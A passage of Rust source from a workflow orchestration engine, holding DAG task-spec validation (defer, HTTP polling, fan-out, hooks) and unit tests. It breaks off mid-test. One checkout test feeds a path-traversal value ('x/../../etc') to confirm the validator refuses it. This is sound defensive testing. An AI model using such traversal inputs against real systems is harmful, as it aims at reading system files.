                // approval is resolved by a person, and re-asking them until
                // they give the answer a condition wants is not a loop, it is
                // pestering. A wait sensor's whole job is to resolve once at a
                // deadline; `repeat` on it would mean "wait again", which is
                // what a longer `for:` already says.
                //
                // The rejection is kept rather than narrowed away because it
                // replaced a *silent* no-op: before the sweep learned `repeat`,
                // a loop on any of these succeeded once and said nothing, which
                // reads as a working workflow.
                if !matches!(task.task_type.as_deref(), None | Some("task") | Some("workflow")) {
                    bail!(
                        "task '{}' cannot combine `repeat` with `type: {}` in DAG '{}' \
                         — `repeat` applies to command tasks and sub-workflow triggers",
                        task.name,
                        task.task_type.as_deref().unwrap_or("task"),
                        spec.name
                    );
                }
            }
            // `defer:` — the external-job park shape.
            if let Some(def) = &task.defer {
                if def.kind.trim().is_empty() {
                    bail!("task '{}' defer.kind is empty in DAG '{}'", task.name, spec.name);
                }
                if def.poll_secs == 0 {
                    bail!(
                        "invalid defer.poll_secs=0 for task '{}' in DAG '{}'; expected >= 1 \
                         (a zero interval hot-loops the sweep against the remote API)",
                        task.name,
                        spec.name
                    );
                }
                if def.poll_secs > MAX_REPEAT_DELAY_SECS {
                    bail!(
                        "invalid defer.poll_secs={} for task '{}' in DAG '{}'; expected <= {} (one year)",
                        def.poll_secs,
                        task.name,
                        spec.name,
                        MAX_REPEAT_DELAY_SECS
                    );
                }
                // A ceiling below one poll interval can only ever be breached
                // before the first poll — the task would fail without the
                // remote job ever being looked at once.
                if let Some(max) = def.max_wait_secs {
                    if max < def.poll_secs {
                        bail!(
                            "invalid defer.max_wait_secs={} for task '{}' in DAG '{}'; must be >= \
                             defer.poll_secs ({}) — a shorter ceiling fails the task before its \
                             remote job is polled even once",
                            max,
                            task.name,
                            spec.name,
                            def.poll_secs
                        );
                    }
                }
                // Both are loop operators over one row, and they disagree about
                // what ends the loop: `repeat` re-runs the command on success,
                // `defer` parks on success and waits for a remote verdict. A row
                // carrying both would re-submit the job every time the poll said
                // "still running".
                if task.repeat.is_some() {
                    bail!(
                        "task '{}' cannot combine `defer` with `repeat` in DAG '{}' — both are \
                         loop operators: `repeat` re-runs the command after each success, `defer` \
                         parks on success until the remote job finishes. Poll with `defer` alone \
                         (defer.poll_secs), or drop `defer` and poll by re-running the command",
                        task.name,
                        spec.name
                    );
                }
                // The submit *is* the command, so the command-less kinds have
                // nothing to defer, and a sub-workflow trigger already parks on
                // its own child run.
                if !matches!(task.task_type.as_deref(), None | Some("task")) {
                    bail!(
                        "task '{}' cannot combine `defer` with `type: {}` in DAG '{}' — `defer` \
                         applies to command tasks: the command is the submit that names the \
                         remote job",
                        task.name,
                        task.task_type.as_deref().unwrap_or("task"),
                        spec.name
                    );
                }
                // A gang expands into N member rows running one command
                // all-or-nothing; a deferred member would park N rows on N
                // remote jobs with no all-or-nothing left anywhere. `gang`
                // already refuses `repeat` for the same reason.
                if task.gang.is_some() {
                    bail!(
                        "task '{}' cannot combine `defer` with `gang` in DAG '{}': a gang is N \
                         co-scheduled members of one command, and deferring makes each member \
                         park on its own remote job — the all-or-nothing the gang exists for is \
                         gone. Defer a single task that submits the parallel job instead",
                        task.name,
                        spec.name
                    );
                }
                // `defer.http:` — the built-in transport. Everything here is
                // checked at SUBMIT, which is the whole point: a typo in
                // `succeed_when` is otherwise a workflow that validates, starts
                // a six-hour job, and only then discovers it cannot read the
                // answer. That is the most expensive possible moment to find a
                // typo, and the cheapest possible check to run.
                if let Some(h) = &def.http {
                    let url = h.url.trim();
                    if url.is_empty() {
                        bail!("task '{}' defer.http.url is empty in DAG '{}'", task.name, spec.name);
                    }
                    // Scheme, not reachability. `{{ handle }}` and any
                    // `{{ param }}` that survived expansion are still in the
                    // string here, so anything stricter would reject URLs that
                    // are fine by the time they are fetched.
                    if !(url.starts_with("http://") || url.starts_with("https://")) {
                        bail!(
                            "task '{}' defer.http.url must be http(s) in DAG '{}' — got '{}'",
                            task.name,
                            spec.name,
                            url
                        );
                    }
                    for hdr in &h.headers {
                        if hdr.name.trim().is_empty() {
                            bail!(
                                "task '{}' has a defer.http header with no name in DAG '{}'",
                                task.name,
                                spec.name
                            );
                        }
                    }
                    let parse_pred = |field: &str, raw: &str| -> Result<()> {
                        crate::jsonpred::Predicate::parse(raw).map(|_| ()).map_err(|e| {
                            anyhow::anyhow!(
                                "task '{}' defer.http.{} in DAG '{}': {}",
                                task.name,
                                field,
                                spec.name,
                                e
                            )
                        })
                    };
                    if let Some(c) = &h.cancel {
                        let curl = c.url.trim();
                        if !(curl.starts_with("http://") || curl.starts_with("https://")) {
                            bail!(
                                "task '{}' defer.http.cancel.url must be http(s) in DAG '{}' — got '{}'",
                                task.name,
                                spec.name,
                                curl
                            );
                        }
                        let m = c.method();
                        if !CANCEL_METHODS.contains(&m.as_str()) {
                            bail!(
                                "task '{}' defer.http.cancel.method in DAG '{}' must be one of {} — got '{}'",
                                task.name,
                                spec.name,
                                CANCEL_METHODS.join(", "),
                                m
                            );
                        }
                    }
                    parse_pred("succeed_when", &h.succeed_when)?;
                    if let Some(f) = &h.fail_when {
                        parse_pred("fail_when", f)?;
                    }
                    if let Some(e) = &h.error_from {
                        crate::jsonpred::Path::parse(e).map_err(|err| {
                            anyhow::anyhow!(
                                "task '{}' defer.http.error_from in DAG '{}': {}",
                                task.name,
                                spec.name,
                                err
                            )
                        })?;
                    }
                }
                // `defer.connection:` — the governed endpoint registry.
                if !cfg!(feature = "enterprise") {
                    if let Some(conn) = def.connection.as_deref() {
                        crate::metrics::record_signpost_hit(
                            crate::metrics::SignpostGate::DeferConnection,
                        );
                        bail!(
                            "task '{}' in DAG '{}' defers on connection '{}': named connections — \
                             one access-controlled, audited registry of compute and warehouse \
                             endpoints, with credentials the workflow never names and a record of \
                             which run used which endpoint — are not in this build — \
                             https://github.com/lucheeseng827/dagron#what-this-build-does-not-do. \
                             This build carries the endpoint with the run: put the host in the \
                             run's `environment:` variables and the credential in the task's env, \
                             resolved at dispatch and masked in task output (docs/CONFIG.md) — \
                             `env: [{{ name: SPARK_API, value: \"{{{{ env.SPARK_API }}}}\" }}, \
                             {{ name: SPARK_TOKEN, value_from: {{ secret: SPARK_TOKEN }} }}]`. \
                             One team with one cluster needs nothing else \
                             (docs/EXTERNAL_JOBS.md). Endpoint resolution plugs in via the \
                             ExternalPoller seam (dagron_engine::Seams).",
                            task.name,
                            spec.name,
                            conn
                        );
                    }
                }
            }
            // `arguments` has exactly two callees, and after expansion only one
            // of them can still be here: a template's are consumed inline, so
            // anything left belongs to a `type: workflow` trigger. Arguments
            // with nothing to pass them to are silently ignored otherwise, which
            // is the failure mode of a parameter that looks configured and is
            // not.
            if !task.arguments.is_empty() && !task.is_workflow() {
                bail!(
                    "task '{}' sets `arguments` with no `template` or `type: workflow` to pass them to in DAG '{}'",
                    task.name,
                    spec.name
                );
            }
            // After expansion every task must be a runnable leaf. A surviving
            // `template` or an empty `command` means expansion missed something.
            if task.template.is_some() {
                bail!(
                    "task '{}' still references template '{}' after expansion in DAG '{}'",
                    task.name,
                    task.template.as_deref().unwrap_or(""),
                    spec.name
                );
            }
            // A command is required for an ordinary task; an approval gate (waits
            // for a human), a sub-workflow trigger (runs a child workflow, #23),
            // and a wait sensor (defers on a timer, #27) have none, so they are exempt.
            if task.command.is_empty() && !task.runs_no_command() {
                bail!(
                    "task '{}' has no command in DAG '{}' (a leaf task needs a command)",
                    task.name,
                    spec.name
                );
            }
            let idx = graph.add_node(task.name.clone());
            node_index.insert(task.name.clone(), idx);
        }

        // A hook task is a finalizer: nothing may depend on it (it is auto-wired
        // to depend on everything else). Catch a hand-written `depends_on: [hook]`.
        let hook_names: std::collections::HashSet<&str> =
            spec.tasks.iter().filter(|t| t.hook.is_some()).map(|t| t.name.as_str()).collect();
        for task in &spec.tasks {
            for dep in &task.depends_on {
                let &from = node_index
                    .get(dep)
                    .ok_or_else(|| anyhow::anyhow!("unknown dependency '{dep}' in task '{}'", task.name))?;
                if hook_names.contains(dep.as_str()) {
                    bail!("task '{}' cannot depend on hook task '{dep}'", task.name);
                }
                let &to = node_index.get(&task.name).unwrap();
                graph.add_edge(from, to, ());
            }
        }

        if is_cyclic_directed(&graph) {
            bail!("DAG '{}' contains a cycle", spec.name);
        }

        // A runtime `when` (the only `when:` form surviving expansion) may only
        // reference tasks it depends on — an output the gate is guaranteed to
        // have when readiness is evaluated.
        for task in &spec.tasks {
            if let Some(cond) = &task.when {
                for referenced in crate::expand::when_output_refs(cond) {
                    if !task.depends_on.contains(&referenced) {
                        bail!(
                            "task '{}' when references '{{{{ tasks.{referenced}.output }}}}' but does \
                             not depend on '{referenced}' in DAG '{}' — add it to depends_on",
                            task.name,
                            spec.name
                        );
                    }
                }
            }
        }

        // A runtime fan-out reads an upstream task's output, so it carries the
        // same rule as a runtime `when:` — and needs it more: `when:` only
        // gates a task, while this decides how many of it there are. Reading
        // the output of a task that has not necessarily run would make the
        // instance count depend on scheduling order.
        //
        // Only the *reference* rules live here. The shape rules (one fan-out
        // source, not on a call, not on a gang, command tasks only) are in
        // `expand.rs`, because this validator runs on the **expanded** graph:
        // by the time it sees a task that set both `with_items` and
        // `with_output_of`, the first has already fanned it out and is gone
        // from the leaf, so the conflict is invisible here.
        for task in &spec.tasks {
            let Some(producer) = &task.with_output_of else { continue };
            // Both checks are instance-aware, because this validator runs on
            // the EXPANDED graph: a producer that was itself fanned out no
            // longer exists under its authored name — expansion replaced
            // `regions` with `regions.0`, `regions.1`, … and rewired this
            // task's `depends_on` onto them. Comparing the authored name
            // against node names and dependency names directly is what used to
            // refuse a chained fan-out at submit.
            // The cheap check first, and the order is load-bearing rather than
            // stylistic. Dependencies were already proven to be real nodes
            // above ("unknown dependency"), so a non-empty result here proves
            // the producer exists — the scan below is only ever needed to
            // explain a failure. Reversed, every `with_output_of` task pays an
            // O(nodes) scan on the happy path, and the expanded graph runs to
            // `DAGRON_MAX_TASKS_PER_RUN` (100k), on the synchronous submit
            // path.
            if crate::expand::fanout_producer_rows(producer, &task.depends_on).is_empty() {
                // Nothing matched. Distinguish a typo from a real task this
                // one simply does not depend on, so the message names the
                // actual mistake — this is the error path, so the scan is free.
                let prefix = format!("{producer}.");
                let known = node_index.contains_key(producer)
                    || node_index.keys().any(|k| k.starts_with(&prefix));
                if !known {
                    bail!(
                        "task '{}' with_output_of names unknown task '{producer}' in DAG '{}'",
                        task.name,
                        spec.name
                    );
                }
                bail!(
                    "task '{}' fans out over '{producer}' output but does not depend on \
                     '{producer}' in DAG '{}' — add it to depends_on",
                    task.name,
                    spec.name
                );
            }
            if producer == &task.name {
                bail!(
                    "task '{}' cannot fan out over its own output in DAG '{}'",
                    task.name,
                    spec.name
                );
            }
        }

        // `result_from` must name a real, non-hook task (a hook is a finalizer, not
        // a result-bearing leaf) so the run's result is always well-defined.
        if let Some(rf) = &spec.result_from {
            if !node_index.contains_key(rf) {
                bail!("result_from names unknown task '{rf}' in DAG '{}'", spec.name);
            }
            if hook_names.contains(rf.as_str()) {
                bail!("result_from cannot name hook task '{rf}' in DAG '{}'", spec.name);
            }
        }

        Ok(Self {
            spec,
            parameters: BTreeMap::new(),
            team_caps: None,
            compiled_action: false,
            graph,
            node_index,
        })
    }

    /// This graph's run made of `spec` instead: built and checked anew
    /// ([`Self::from_spec`]), with the parameters and the team caps this one
    /// carries, which a graph built from a spec alone has none of.
    pub fn rebuilt(&self, spec: DagSpec) -> Result<Self> {
        Ok(Self {
            parameters: self.parameters.clone(),
            team_caps: self.team_caps.clone(),
            compiled_action: self.compiled_action,
            ..Self::from_spec(spec)?
        })
    }

    /// Whether this graph was built as a run compiled from an action
    /// workflow ([`Self::from_compiled_yaml_with_params`]).
    pub fn is_compiled_action(&self) -> bool {
        self.compiled_action
    }

    /// Refuse a run of this graph under a name reserved for compiled action
    /// runs ([`crate::action::refuse_reserved_name`]), unless it was built
    /// as one. Asked where every run is made.
    pub fn refuse_reserved_name(&self) -> Result<()> {
        if self.compiled_action {
            return Ok(());
        }
        crate::action::refuse_reserved_name(&self.spec.name)
    }

    /// This graph, to be made within `caps`, which the transaction that
    /// writes its run holds it to (see the field).
    pub fn within_team_caps(mut self, caps: std::sync::Arc<crate::inflight::TeamCaps>) -> Self {
        self.team_caps = Some(caps);
        self
    }

    /// How many runs of its team may be in flight for its run to be made:
    /// `None` where no cap it was given names the team.
    pub fn team_cap(&self) -> Option<i64> {
        self.team_caps.as_ref()?.cap(self.spec.team())
    }

    /// Number of incoming edges (direct dependencies) for a task.
    pub fn dep_count(&self, task_name: &str) -> usize {
        let idx = self.node_index[task_name];
        self.graph
            .edges_directed(idx, petgraph::Direction::Incoming)
            .count()
    }

    pub fn task_spec(&self, task_name: &str) -> Option<&TaskSpec> {
        self.spec.tasks.iter().find(|t| t.name == task_name)
    }

    /// How many task ROWS `create_run` will insert for this graph.
    ///
    /// Not `spec.tasks.len()`: matrix and `template:` expansion has already
    /// happened by the time a `DagGraph` exists, but a `gang:` task is still one
    /// spec that becomes `size` rows (`<name>.<rank>`). Admission control counts
    /// what lands in the datastore, so it has to count the same way — otherwise a
    /// run of ten 64-member gangs is admitted as ten tasks and arrives as 640.
    pub fn task_row_count(&self) -> i64 {
        self.spec
            .tasks
            .iter()
            .map(|t| t.gang.as_ref().map(|g| g.size as i64).unwrap_or(1))
            .sum()
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Runner-class validation: charset/length rules plus the reserved `other`
    /// (the metrics tail bucket) — a spec-level `other` would collide with the
    /// aggregated `runner_class="other"` series.
    /// `services:` are kept on a command task and on every instance of a
    /// fan-out, with the run's parameters filled in, are stored with the task,
    /// and are refused where one could not be run or found, or where the task
    /// runs no command to be beside.
    #[test]
    fn a_task_s_services_are_a_command_task_s_and_each_is_checked() {
        let y = |tasks: &str| format!("name: svc\nparameters: {{ pg: \"16\" }}\ntasks:\n{tasks}");
        let g = DagGraph::from_yaml(&y(r#"  - name: test
    command: ["make", "test"]
    services:
      - name: pg
        image: "postgres:{{ pg }}-alpine"
        env: [{ name: POSTGRES_PASSWORD, value: pw }]
        ready: pg_isready -h localhost -U postgres
      - { name: cache, image: "redis:7", ready: [redis-cli, ping] }
  - name: each
    command: ["true"]
    with_items: [a, b]
    services: [{ name: db, image: "db:{{ item }}" }]
  - { name: plain, command: ["true"] }
"#))
        .expect("services parse");
        let test = g.task_spec("test").unwrap();
        assert_eq!(test.services.len(), 2);
        assert_eq!(
            test.services[0].image, "postgres:16-alpine",
            "the run's parameter"
        );
        assert_eq!(
            test.services[1].ready,
            Some(crate::service::Ready::Exec(vec![
                "redis-cli".into(),
                "ping".into()
            ]))
        );
        let leaves: Vec<_> = g
            .spec
            .tasks
            .iter()
            .filter(|t| t.name.starts_with("each"))
            .collect();
        let images: Vec<&str> = leaves
            .iter()
            .map(|t| t.services[0].image.as_str())
            .collect();
        assert_eq!(images, ["db:a", "db:b"], "each instance its own");
        assert!(g.task_spec("plain").unwrap().services.is_empty());
        // As a run stores a task, and reads it back.
        let stored = serde_json::to_value(g.task_spec("test").unwrap()).unwrap();
        assert_eq!(
            stored["services"][0]["ready"],
            "pg_isready -h localhost -U postgres"
        );
        let back: TaskSpec = serde_json::from_value(stored).unwrap();
        assert_eq!(back.services[0].name, "pg");
        let plain = serde_json::to_value(g.task_spec("plain").unwrap()).unwrap();
        assert!(plain.get("services").is_none());

        // A service's variable may be a secret, kept by its name as a task's
        // is, and resolved at dispatch.
        let secret = DagGraph::from_yaml(&y(
            "  - name: t\n    command: [\"x\"]\n    services: [{ name: pg, image: x, env: [{ name: POSTGRES_PASSWORD, value_from: { secret: db-pw } }] }]\n",
        ))
        .unwrap();
        let var = &secret.task_spec("t").unwrap().services[0].env[0];
        assert_eq!(
            var.value_from.as_ref().map(|s| s.secret.as_str()),
            Some("db-pw")
        );
        assert!(var.value.is_empty(), "the value is never in the spec");

        for (task, why) in [
            ("    command: [\"x\"]\n    services: [{ name: Pg, image: x }]\n", "not a service's name"),
            ("    command: [\"x\"]\n    services: [{ name: pg, image: \"{{ nope }}\" }]\n", "a parameter the run does not have"),
            ("    command: [\"x\"]\n    services: [{ name: pg, image: x }, { name: pg, image: y }]\n", "two are named 'pg'"),
            ("    command: [\"x\"]\n    services: [{ name: pg, image: x, ports: [5432] }]\n", "unknown field `ports`"),
            ("    type: approval\n    services: [{ name: pg, image: x }]\n", "only command tasks"),
            ("    type: wait\n    wait: { for: 10s }\n    services: [{ name: pg, image: x }]\n", "only command tasks"),
        ] {
            let err = DagGraph::from_yaml(&y(&format!("  - name: t\n{task}")))
                .err()
                .unwrap_or_else(|| panic!("{task:?} was taken"));
            assert!(format!("{err:#}").contains(why), "{task:?}: {err:#}");
        }
    }

    /// `docker_daemon:` is kept on a command task and each instance of it,
    /// written back only where it is set, and is refused where the daemon
    /// would not be one more service of a command task.
    #[test]
    fn a_task_s_docker_daemon_is_one_more_service_of_a_command_task() {
        let y = |tasks: &str| format!("name: dind\ntasks:\n{tasks}");
        let g = DagGraph::from_yaml(&y(r#"  - name: image
    command: ["docker", "build", "."]
    docker_daemon: true
  - name: each
    command: ["true"]
    with_items: [a, b]
    docker_daemon: true
  - { name: plain, command: ["true"] }
"#))
        .expect("docker_daemon parses");
        assert!(g.task_spec("image").unwrap().docker_daemon);
        assert!(g
            .spec
            .tasks
            .iter()
            .filter(|t| t.name.starts_with("each"))
            .all(|t| t.docker_daemon));
        let stored = serde_json::to_value(g.task_spec("image").unwrap()).unwrap();
        assert_eq!(stored["docker_daemon"], true);
        let plain = serde_json::to_value(g.task_spec("plain").unwrap()).unwrap();
        assert!(plain.get("docker_daemon").is_none());

        let eight: Vec<String> = (0..crate::service::MAX_SERVICES)
            .map(|i| format!("{{ name: s{i}, image: x }}"))
            .collect();
        let eight = format!(
            "    command: [\"x\"]\n    docker_daemon: true\n    services: [{}]\n",
            eight.join(", ")
        );
        for (task, why) in [
            ("    type: approval\n    docker_daemon: true\n", "only command tasks"),
            ("    command: [\"x\"]\n    docker_daemon: true\n    services: [{ name: docker, image: x }]\n", "the daemon is the service of that name"),
            (eight.as_str(), "the daemon is one more"),
            // Only the engine says a service is the daemon.
            ("    command: [\"x\"]\n    services: [{ name: d, image: x, daemon: true }]\n", "unknown field `daemon`"),
        ] {
            let err = DagGraph::from_yaml(&y(&format!("  - name: t\n{task}")))
                .err()
                .unwrap_or_else(|| panic!("{task:?} was taken"));
            assert!(format!("{err:#}").contains(why), "{task:?}: {err:#}");
        }
    }

    /// A repeated `depends_on` entry is one dependency, not two: the graph,
    /// the stored spec and the run's dependency rows must all see it once,
    /// or run creation dies on the dependency table's uniqueness and the
    /// submitted workflow never runs.
    #[test]
    fn a_repeated_depends_on_entry_is_one_dependency() {
        let g = DagGraph::from_yaml(
            "name: w\ntasks:\n  - { name: b, command: [\"x\"] }\n  - { name: a, command: [\"y\"], depends_on: [b, b] }\n",
        )
        .expect("a repeated depends_on entry parses");
        assert_eq!(g.task_spec("a").unwrap().depends_on, vec!["b".to_string()]);
    }

    /// A UTF-8 byte-order mark (what a Windows editor saves) is not part
    /// of the first key.
    #[test]
    fn a_bom_prefixed_workflow_parses() {
        let g = DagGraph::from_yaml("\u{FEFF}name: w\ntasks:\n  - { name: a, command: [\"x\"] }\n")
            .expect("a BOM-prefixed workflow parses");
        assert_eq!(g.spec.name, "w");
    }

    /// A fan-out counted at run time inside a template reads its sibling by
    /// the sibling's expanded name, as `depends_on`, `when` and `env_from` do:
    /// left as authored, the fan-out named a task the run does not have.
    #[test]
    fn a_template_s_runtime_fan_out_follows_its_renamed_producer() {
        let g = DagGraph::from_yaml(
            "name: w\ntemplates:\n  - name: stage\n    tasks:\n      - { name: list, command: [\"ls\"] }\n      \
             - name: each\n        command: [\"echo\", \"{{ item }}\"]\n        depends_on: [list]\n        \
             with_output_of: list\n\
             tasks:\n  - { name: dev, template: stage }\n",
        )
        .expect("a template's runtime fan-out expands and passes the submit check");
        assert_eq!(
            g.task_spec("dev.each").unwrap().with_output_of.as_deref(),
            Some("dev.list")
        );
    }

    /// `env_from:` is kept on a command task as it is written, names a task
    /// the task depends on, follows that task where a template renames it,
    /// and is refused where it could not be given.
    #[test]
    fn a_task_s_env_from_names_what_it_reads_of_a_task_it_depends_on() {
        let g = DagGraph::from_yaml(
            "name: w\ntasks:\n  - { name: build, command: [\"x\"] }\n  - name: use\n    command: [\"y\"]\n    \
             depends_on: [build]\n    env_from:\n      - { name: BUILT, task: build, read: last_line }\n      \
             - { name: HOW, task: build, read: status }\n",
        )
        .expect("env_from parses");
        let used = g.task_spec("use").unwrap();
        assert_eq!(
            used.env_from,
            [
                EnvFrom {
                    name: "BUILT".into(),
                    task: "build".into(),
                    read: Read::LastLine
                },
                EnvFrom {
                    name: "HOW".into(),
                    task: "build".into(),
                    read: Read::Status
                },
            ]
        );
        // As the run stores it, and absent where a task has none.
        let stored = serde_json::to_value(used).unwrap();
        assert_eq!(
            stored["env_from"][0],
            serde_json::json!({ "name": "BUILT", "task": "build", "read": "last_line" })
        );
        let back: TaskSpec = serde_json::from_value(stored).unwrap();
        assert_eq!(back.env_from, used.env_from);
        assert!(serde_json::to_value(g.task_spec("build").unwrap())
            .unwrap()
            .get("env_from")
            .is_none());

        // Inside a template the task it names is renamed with its sibling.
        let g = DagGraph::from_yaml(
            "name: w\ntemplates:\n  - name: stage\n    tasks:\n      - { name: check, command: [\"decide\"] }\n      \
             - name: ship\n        command: [\"ship\"]\n        depends_on: [check]\n        \
             env_from: [{ name: DECIDED, task: check, read: last_line }]\n\
             tasks:\n  - { name: dev, template: stage }\n",
        )
        .expect("a template's env_from expands");
        assert_eq!(
            g.task_spec("dev.ship").unwrap().env_from[0].task,
            "dev.check"
        );

        for (task, why) in [
            ("    command: [\"y\"]\n    env_from: [{ name: B, task: build, read: status }]\n", "does not depend on"),
            ("    command: [\"y\"]\n    depends_on: [build]\n    env_from: [{ name: B, task: nobody, read: status }]\n", "reads task 'nobody'"),
            ("    command: [\"y\"]\n    depends_on: [build]\n    env_from: [{ name: 1B, task: build, read: status }]\n", "not a variable's name"),
            ("    command: [\"y\"]\n    depends_on: [build]\n    env_from: [{ name: B, task: build, read: output }]\n", "unknown variant `output`"),
            ("    command: [\"y\"]\n    depends_on: [build]\n    env_from: [{ name: B, task: build, read: status, when: x }]\n", "unknown field `when`"),
            ("    command: [\"y\"]\n    depends_on: [build]\n    env: [{ name: B, value: x }]\n    env_from: [{ name: B, task: build, read: status }]\n", "B is set twice"),
            ("    command: [\"y\"]\n    depends_on: [build]\n    env_from: [{ name: B, task: build, read: status }, { name: B, task: build, read: last_line }]\n", "B is set twice"),
            ("    type: approval\n    depends_on: [build]\n    env_from: [{ name: B, task: build, read: status }]\n", "only command tasks"),
        ] {
            let yaml = format!("name: w\ntasks:\n  - {{ name: build, command: [\"x\"] }}\n  - name: use\n{task}");
            let err = DagGraph::from_yaml(&yaml)
                .err()
                .unwrap_or_else(|| panic!("{task:?} was taken"));
            assert!(format!("{err:#}").contains(why), "{task:?}: {err:#}");
        }
    }

    /// A task that was fanned out is several tasks, and a variable is given
    /// from one: the refusal says that, and not that the task is not depended
    /// on. One of them is read by its own name.
    #[test]
    fn env_from_reads_one_task_of_a_fan_out_by_its_name() {
        let with = |env_from: &str| {
            format!(
                "name: w\ntasks:\n  - {{ name: build, command: [\"x\", \"{{{{ item }}}}\"], with_items: [a, b] }}\n  \
                 - name: use\n    command: [\"y\"]\n    depends_on: [build]\n    env_from: [{env_from}]\n"
            )
        };
        let err = DagGraph::from_yaml(&with("{ name: B, task: build, read: status }"))
            .err()
            .expect("the name as written is none of the tasks");
        let said = format!("{err:#}");
        assert!(
            said.contains("B reads task 'build', which is 2 tasks in this run ('build.0', …)")
                && said.contains("with_output_of")
                && !said.contains("does not depend on"),
            "{said}"
        );
        let g = DagGraph::from_yaml(&with("{ name: B, task: build.1, read: status }"))
            .expect("one of them is read by its name");
        assert_eq!(g.task_spec("use").unwrap().env_from[0].task, "build.1");
    }

    /// A task's last line is the last it printed that is not empty, whatever
    /// ended its lines.
    #[test]
    fn the_last_line_is_the_last_that_is_not_empty() {
        for (output, last) in [
            ("a\nb\n", "b"),
            ("a\r\nb\r\n\r\n", "b"),
            ("only", "only"),
            ("a\n  \n\t\n", "a"),
            ("x\n b \n", " b "),
            ("", ""),
            ("\n\n", ""),
        ] {
            assert_eq!(last_line(output), last, "{output:?}");
        }
    }

    /// `workspace:` is kept on a command task, and on every instance of a
    /// fan-out, and refused where it could mean nothing: a size that is not
    /// one, a key it does not take, a task that runs no command.
    #[test]
    fn a_workspace_is_a_command_task_s_and_its_size_is_a_size() {
        let g = DagGraph::from_yaml(
            r#"
name: ws
tasks:
  - name: build
    command: ["make"]
    workspace: { size: 20Gi }
  - name: test
    command: ["make", "test-{{ item }}"]
    with_items: [unit, e2e]
    workspace: {}
  - name: plain
    command: ["true"]
"#,
        )
        .expect("workspaces parse");
        let build = g.task_spec("build").unwrap().workspace.as_ref().unwrap();
        assert_eq!(build.size_bytes(), Some(20 << 30));
        let leaves: Vec<_> = g.spec.tasks.iter().filter(|t| t.name.starts_with("test")).collect();
        assert_eq!(leaves.len(), 2);
        assert!(leaves.iter().all(|t| t.workspace == Some(Default::default())), "each instance its own");
        assert!(g.task_spec("plain").unwrap().workspace.is_none());
        // Not written back when absent, so a stored spec without one is unchanged.
        let stored = serde_json::to_value(g.task_spec("plain").unwrap()).unwrap();
        assert!(stored.get("workspace").is_none());

        for (bad, says) in [
            ("    command: [\"make\"]\n    workspace: { size: 20GB }\n", "not a size"),
            ("    command: [\"make\"]\n    workspace: { size: \"0\" }\n", "zero"),
            ("    command: [\"make\"]\n    workspace: { caches: [] }\n", "unknown field `caches`"),
            (
                "    command: [\"make\"]\n    workspace: { cache: [{ prefix: \"a b\", paths: [/x] }] }\n",
                "not a name",
            ),
            ("    type: approval\n    workspace: {}\n", "only command tasks"),
            ("    type: wait\n    wait: { for: 10s }\n    workspace: {}\n", "only command tasks"),
        ] {
            let yaml = format!("name: ws\ntasks:\n  - name: t\n{bad}");
            let err = DagGraph::from_yaml(&yaml).err().unwrap_or_else(|| panic!("must reject:\n{yaml}"));
            assert!(format!("{err:#}").contains(says), "{yaml}\n{err:#}");
        }
    }

    /// A checkout is the run's: `{{ ci_sha }}` and its like are filled from
    /// the run's parameters when the run is made, and checked as they are
    /// then, so a run that names no commit is refused there.
    #[test]
    fn a_checkout_is_filled_from_the_run_s_parameters_and_checked_then() {
        let yaml = r#"
name: ci
parameters: { ci_sha: "", ci_repo: "" }
tasks:
  - name: build
    command: ["make"]
    workspace:
      checkout:
        repository: "https://github.com/{{ ci_repo }}.git"
        commit: "{{ ci_sha }}"
"#;
        let sha = "4b4708e725f29891d22b4c96af9f0a403ff51c7c";
        let params = BTreeMap::from([
            ("ci_sha".to_string(), sha.to_string()),
            ("ci_repo".to_string(), "acme/widgets".to_string()),
        ]);
        let g = DagGraph::from_yaml_with_params(yaml, &params).expect("a run with its commit");
        let checkout = g
            .task_spec("build")
            .unwrap()
            .workspace
            .as_ref()
            .unwrap()
            .checkout
            .clone()
            .unwrap();
        assert_eq!(checkout.repository, "https://github.com/acme/widgets.git");
        assert_eq!(checkout.commit, sha);

        // Without the run's parameters: no commit, refused.
        let err = DagGraph::from_yaml(yaml).err().expect("refused");
        assert!(
            format!("{err:#}").contains("workspace.checkout.commit"),
            "{err:#}"
        );
        // A parameter the spec does not have stays a template, and is refused.
        let undeclared = yaml.replace("{{ ci_sha }}", "{{ sha }}");
        let err = DagGraph::from_yaml_with_params(&undeclared, &params)
            .err()
            .expect("refused");
        assert!(
            format!("{err:#}").contains("names a parameter the run does not have"),
            "{err:#}"
        );
        // A repository a caller could point at a file, refused whatever fills it.
        let file = BTreeMap::from([
            ("ci_sha".to_string(), sha.to_string()),
            ("ci_repo".to_string(), "x/../../etc".to_string()),
        ]);
        assert!(DagGraph::from_yaml_with_params(yaml, &file).is_err());
        // A checkout is a workspace's: a task that runs no command has none.
        let approval = "name: ws\ntasks:\n  - name: t\n    type: approval\n    workspace: { checkout: { repository: \"https://h/r\", commit: \"4b4708e725f29891d22b4c96af9f0a403ff51c7c\" } }\n";
        let err = DagGraph::from_yaml(approval).err().expect("refused");
        assert!(format!("{err:#}").contains("only command tasks"), "{err:#}");
    }

    #[test]
    fn runner_class_validation_rules() {
        // `resources.gpu` sugar folds into effective limits; explicit keys win.
        let gpu_yaml = r#"
name: gpu_sugar
tasks:
  - name: train
    command: ["python", "train.py"]
    resources: { gpu: { count: 2 } }
  - name: mig
    command: ["python", "infer.py"]
    resources:
      limits: { "nvidia.com/mig-1g.5gb": "4" }
      gpu: { count: 1, resource: "nvidia.com/mig-1g.5gb" }
"#;
        let g = DagGraph::from_yaml(gpu_yaml).expect("gpu sugar parses");
        let train = g.task_spec("train").unwrap().resources.as_ref().unwrap();
        assert_eq!(train.effective_limits().get("nvidia.com/gpu"), Some(&"2".to_string()));
        let mig = g.task_spec("mig").unwrap().resources.as_ref().unwrap();
        assert_eq!(
            mig.effective_limits().get("nvidia.com/mig-1g.5gb"),
            Some(&"4".to_string()),
            "an explicit limits entry outranks the sugar"
        );
        assert!(
            DagGraph::from_yaml(
                "name: g0\ntasks:\n  - name: t\n    command: [\"true\"]\n    resources: { gpu: { count: 0 } }\n"
            )
            .is_err(),
            "gpu.count=0 is rejected"
        );

        // `gang:` validation: size >= 2, leaf single-attempt tasks only.
        assert!(DagGraph::from_yaml(
            "name: g\ntasks:\n  - name: t\n    command: [\"true\"]\n    gang: { size: 4 }\n"
        )
        .is_ok());
        for bad in [
            "name: g\ntasks:\n  - name: t\n    command: [\"true\"]\n    gang: { size: 1 }\n",
